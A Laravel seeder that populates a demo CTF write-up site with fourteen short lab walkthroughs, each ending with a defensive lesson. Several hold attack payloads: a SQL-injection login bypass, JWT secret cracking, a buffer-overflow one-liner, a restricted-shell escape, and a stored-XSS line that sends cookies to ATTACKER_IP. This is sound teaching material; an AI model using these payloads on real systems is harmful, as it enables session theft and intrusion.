<?php

namespace Database\Seeders;

use App\Models\User;
use Illuminate\Database\Seeder;

class DatabaseSeeder extends Seeder
{
    public function run(): void
    {
        // The "test" account is the one from the README
        $users = [
            'test' => User::factory()->create(['name' => 'Test User', 'email' => 'test@example.com']),
            'arben' => User::factory()->create(['name' => 'Arben Krasniqi', 'email' => 'arben@example.com']),
            'elira' => User::factory()->create(['name' => 'Elira Dauti', 'email' => 'elira@example.com']),
            'blerim' => User::factory()->create(['name' => 'Blerim Selimi', 'email' => 'blerim@example.com']),
            'mira' => User::factory()->create(['name' => 'Mira Petrovska', 'email' => 'mira@example.com']),
        ];

        foreach ($this->writeups() as $data) {
            $writeup = $users[$data['author']]->writeups()->create([
                'title' => $data['title'],
                'category' => $data['category'],
                'difficulty' => $data['difficulty'],
                'platform' => $data['platform'],
                'body' => $data['body'],
            ]);

            // Spread the dates so the list looks natural
            $date = now()->subDays($data['days_ago']);
            $writeup->forceFill(['created_at' => $date, 'updated_at' => $date])->save();
        }
    }

    private function writeups(): array
    {
        return [
            [
                'author' => 'test',
                'title' => 'Bypassing a login form with SQL injection',
                'category' => 'Web',
                'difficulty' => 'Easy',
                'platform' => 'TryHackMe',
                'days_ago' => 2,
                'body' => <<<'TXT'
Recon
The room gave me a single IP address. A full port scan showed only port 80 open, running a PHP app with a login form at /login.php.

nmap -sV -p- 10.10.10.5

Exploitation
Before reaching for sqlmap, I tried the classic payload in the username field:

admin' OR '1'='1' -- -

The query became: SELECT * FROM users WHERE username = 'admin' OR '1'='1' -- -' AND password = ''. Since 1=1 is always true and everything after the comment marker is ignored, the check passed and I landed on the admin dashboard.

Lesson
The developer built the SQL string by joining user input directly. Prepared statements with bound parameters would have stopped this completely.

Flag
THM{sql_login_bypassed}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Cracking a weak JWT secret',
                'category' => 'Web',
                'difficulty' => 'Medium',
                'platform' => 'HackTheBox',
                'days_ago' => 5,
                'body' => <<<'TXT'
Recon
After logging in as a normal user, the app set a cookie called token. It had three parts separated by dots, so it looked like a JWT. Decoding it on jwt.io showed the HS256 algorithm and a claim saying my role was user.

Exploitation
HS256 tokens are signed with a shared secret, so if the secret is weak I can crack it offline and sign my own tokens. I saved the token to a file and ran hashcat in JWT mode with the rockyou wordlist:

hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt

It cracked in a few seconds: the secret was secret123. I used it to sign a new token with the role changed to admin, replaced the cookie in my browser and refreshed. The /admin page opened.

Lesson
Use a long random secret for signing tokens, and never trust a role that only lives inside the client's token without a strong signature.

Flag
HTB{w34k_jwt_s3cr3t}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Reading hidden data from a PCAP file',
                'category' => 'Forensics',
                'difficulty' => 'Easy',
                'platform' => 'picoCTF',
                'days_ago' => 8,
                'body' => <<<'TXT'
Recon
The challenge gave me a file called capture.pcap. I opened it in Wireshark and checked Statistics, then Protocol Hierarchy. Most of the traffic was HTTP, but there was a small amount of FTP.

Exploitation
FTP sends everything in plain text, so I applied the display filter ftp. The USER and PASS commands were visible right away. Then I filtered ftp-data, right-clicked a packet and chose Follow, then TCP Stream. The stream contained the content of a file called notes.txt, and the flag was on the last line.

Lesson
Never use plain FTP for sensitive data. SFTP or FTPS encrypts the traffic, so a capture like this would be useless to an attacker.

Flag
picoCTF{ftp_1s_n0t_s3cure}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Buffer overflow on a retro binary',
                'category' => 'Pwn',
                'difficulty' => 'Hard',
                'platform' => 'HackTheBox',
                'days_ago' => 12,
                'body' => <<<'TXT'
Recon
I started with checksec on the binary. It was a 64-bit ELF with no stack canary and no PIE, so addresses stay the same on every run. The source showed a vulnerable gets() call into a 64-byte buffer, and a function called win() that prints the flag but is never called.

Finding the offset
I generated a cyclic pattern, ran the binary in gdb and let it crash:

cyclic 200

Looking at the value that ended up in the return address and asking cyclic for its position gave an offset of 72 bytes.

Exploitation
The plan is a ret2win: fill 72 bytes, then overwrite the return address with the address of win(), which I found with objdump.

python3 -c "import sys; sys.stdout.buffer.write(b'A'*72 + b'\x96\x11\x40\x00\x00\x00\x00\x00')" | ./vuln

On the first try it crashed inside win(). This is a stack alignment problem, so I added a plain ret gadget before the win address and it worked.

Lesson
Canaries, PIE and replacing gets() with fgets() would each have blocked this attack.

Flag
HTB{r3t2w1n_pwn3d}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Finding the flag in image metadata',
                'category' => 'Forensics',
                'difficulty' => 'Easy',
                'platform' => 'TryHackMe',
                'days_ago' => 16,
                'body' => <<<'TXT'
Recon
The challenge was only a JPG file with a nice landscape photo. Nothing suspicious when I looked at it, so I checked the metadata.

exiftool photo.jpg

Exploitation
Most fields were normal (camera, date, resolution), but the Comment field contained a long string ending with an equals sign. That ending is a typical sign of Base64. I decoded it in the terminal:

echo "<the comment string>" | base64 -d

The decoded text was the flag. I also ran strings and binwalk on the file to make sure nothing else was hidden inside, but there was nothing.

Lesson
Metadata is easy to forget. Remove it from images before publishing them, and always run exiftool first in forensics challenges.

Flag
THM{m3tadata_t3lls_all}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Broken access control on the admin panel',
                'category' => 'Web',
                'difficulty' => 'Easy',
                'platform' => 'TryHackMe',
                'days_ago' => 20,
                'body' => <<<'TXT'
Recon
After registering an account, the profile page loaded its data from an API call to /api/user/5. That number was my own user id, so I wondered if the server checked who was asking.

Exploitation
This is called an IDOR (insecure direct object reference). I changed the id in the URL one step at a time. Ids 4 and 3 returned other users' details. Id 1 returned the administrator, including a field with the flag. The server only checked that I was logged in, not that the data belonged to me.

Lesson
Every request that returns private data must check that the logged-in user is allowed to see that specific record. In Laravel, a policy does exactly this.

Flag
THM{idor_is_everywhere}
TXT,
            ],
            [
                'author' => 'test',
                'title' => 'Decoding a multi-layer cipher',
                'category' => 'Crypto',
                'difficulty' => 'Medium',
                'platform' => 'picoCTF',
                'days_ago' => 25,
                'body' => <<<'TXT'
Recon
The challenge file contained one long line of text that looked random. It used only letters, numbers, plus and slash characters, and it ended with two equals signs. That pattern is Base64.

Exploitation
I peeled it layer by layer in CyberChef:

1. From Base64 gave a string of hexadecimal digits.
2. From Hex gave text that looked like gibberish but kept its spaces and punctuation.
3. ROT13 turned the gibberish into readable English with the flag inside.

CyberChef's Magic operation found the same chain automatically, which is handy when you are stuck. Doing it by hand first helps you recognize the patterns later.

Lesson
Encoding is not encryption. Base64, hex and ROT13 hide nothing from someone who recognizes them.

Flag
picoCTF{l4yers_upon_l4yers}
TXT,
            ],
            [
                'author' => 'arben',
                'title' => 'Reversing a password checker',
                'category' => 'Reverse Engineering',
                'difficulty' => 'Medium',
                'platform' => 'HackTheBox',
                'days_ago' => 3,
                'body' => <<<'TXT'
Recon
The file command said it was a 64-bit ELF. Running strings did not show the password, so it was not stored in plain text. When I ran the program, it asked for a password and printed Access denied.

Analysis
I loaded the binary into Ghidra and opened main. It reads my input and calls a function named check. Inside check there is a loop that takes each character of my input, XORs it with 0x2a and compares the result to a byte in a hardcoded array.

Exploitation
Since XOR is reversible, I just copied the array from Ghidra and XORed every byte with 0x2a in a short Python script. The output was the password in readable text. I typed it in and the program printed the flag.

Lesson
XOR with a fixed key is obfuscation, not protection. Anything the program needs to verify the password can be reversed by whoever holds the binary.

Flag
HTB{x0r_k3y_0x2a}
TXT,
            ],
            [
                'author' => 'arben',
                'title' => 'Tracing a username across social media',
                'category' => 'OSINT',
                'difficulty' => 'Easy',
                'platform' => 'TryHackMe',
                'days_ago' => 7,
                'body' => <<<'TXT'
Recon
The only information given was a username: n0ctis_dev. I started by checking which sites have an account with that name.

python3 sherlock n0ctis_dev

Findings
Sherlock found a GitHub account and an old forum profile. The GitHub profile had one public repository. Looking through its commit history, an early commit had been removed from the latest version of the files, but it was still visible in the history and contained a contact email.

The forum profile had been deleted, but the Wayback Machine had a saved copy. The old bio on that page contained the last part of the answer.

Lesson
Deleted does not mean gone. Old commits and web archives keep information alive. Before publishing anything, assume it stays online forever.

Flag
THM{osint_never_forgets}
TXT,
            ],
            [
                'author' => 'arben',
                'title' => 'Escaping a restricted shell',
                'category' => 'Misc',
                'difficulty' => 'Medium',
                'platform' => 'HackTheBox',
                'days_ago' => 14,
                'body' => <<<'TXT'
Recon
The SSH login worked, but I landed in a restricted bash (rbash). I could not use cd, I could not run commands with a slash in them, and the PATH variable was read-only.

echo $PATH
echo $SHELL

Exploitation
Restricted shells are applied by the login shell, so the easiest trick is to ask SSH to start a different one before the restrictions load:

ssh user@10.10.10.7 -t "bash --noprofile"

That gave me a normal shell. Another option, if the vi editor is allowed, is to open it and type :set shell=/bin/bash followed by :shell. After that I could browse the filesystem and read the flag in the home directory.

Lesson
A restricted shell is not a security boundary. Real isolation needs containers, limited users and proper permissions.

Flag
HTB{rbash_is_no_wall}
TXT,
            ],
            [
                'author' => 'elira',
                'title' => 'Stealing a session cookie with stored XSS',
                'category' => 'Web',
                'difficulty' => 'Medium',
                'platform' => 'TryHackMe',
                'days_ago' => 4,
                'body' => <<<'TXT'
Recon
The site had a comment form, and every comment was shown on a page that an admin bot visited every minute. I posted a harmless test comment with an HTML tag, and it was rendered as real HTML. That means the input was not escaped, so stored XSS was possible.

Exploitation
First I started a small web server on my machine to receive the data:

python3 -m http.server 8000

Then I posted a comment with an image that fails to load and runs JavaScript when it does:

<img src=x onerror="fetch('http://ATTACKER_IP:8000/?c='+document.cookie)">

After about a minute, the admin bot opened the page and my server logged a request containing the admin's session cookie. I pasted that cookie into my browser, refreshed, and I was logged in as the admin.

Lesson
Always escape output. Blade does this automatically with the double curly braces, and marking the cookie HttpOnly would have hidden it from JavaScript.

Flag
THM{xss_c00kie_th3ft}
TXT,
            ],
            [
                'author' => 'elira',
                'title' => 'Breaking RSA with a small public exponent',
                'category' => 'Crypto',
                'difficulty' => 'Hard',
                'platform' => 'picoCTF',
                'days_ago' => 10,
                'body' => <<<'TXT'
Recon
The challenge gave me three numbers: n, e and c. The public exponent e was 3, while n was a very large number. In RSA the ciphertext is c = m^e mod n.

Idea
If the message m is short, then m cubed can be smaller than n. In that case the modulo never happens, so c is exactly m cubed and I can just take the integer cube root. No factoring needed.

Exploitation
A short Python script did it:

from gmpy2 import iroot
from Crypto.Util.number import long_to_bytes

m = iroot(c, 3)[0]
print(long_to_bytes(m))

The cube root was exact, and converting the number to bytes gave the flag as readable text.

Lesson
Textbook RSA without padding is unsafe. Real systems use OAEP padding and a standard exponent like 65537, so the message is always large enough to wrap around the modulus.

Flag
picoCTF{cub3_r00t_rsa}
TXT,
            ],
            [
                'author' => 'blerim',
                'title' => 'Finding a hidden backup with gobuster',
                'category' => 'Web',
                'difficulty' => 'Easy',
                'platform' => 'TryHackMe',
                'days_ago' => 6,
                'body' => <<<'TXT'
Recon
The homepage was just a static page with nothing to click. When there are no visible links, the next step is to search for hidden directories.

gobuster dir -u http://10.10.10.5 -w /usr/share/wordlists/dirb/common.txt

Findings
Gobuster returned a few normal paths and one interesting one: /backup. Inside was a file called site.zip. It asked for a password when I tried to open it.

Exploitation
I converted the zip into a hash that John the Ripper understands, and cracked it with the rockyou wordlist:

zip2john site.zip > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

The password was weak and cracked in seconds. Inside the archive, config.php contained the flag in a comment.

Lesson
Never leave backups or archives in a web-accessible folder, and never protect them with a weak password.

Flag
THM{dont_leave_backups_around}
TXT,
            ],
            [
                'author' => 'mira',
                'title' => 'Recovering a deleted file from a disk image',
                'category' => 'Forensics',
                'difficulty' => 'Medium',
                'platform' => 'CTFtime',
                'days_ago' => 9,
                'body' => <<<'TXT'
Recon
I was given a disk image called disk.img and told that someone deleted an important file. First I checked what kind of filesystem it had:

file disk.img
mmls disk.img

Exploitation
Deleting a file usually only removes its directory entry, while the data stays on disk until it is overwritten. The Sleuth Kit can list entries, including deleted ones (they are marked with an asterisk):

fls -r disk.img

The output showed a deleted file called secret.txt with inode number 42. I then extracted its content directly by inode:

icat disk.img 42

The file was still intact, and it contained the flag.

Lesson
Deleting a file does not erase it. To remove data for good, overwrite it or use full-disk encryption.

Flag
flag{deleted_is_not_gone}
TXT,
            ],
        ];
    }
}
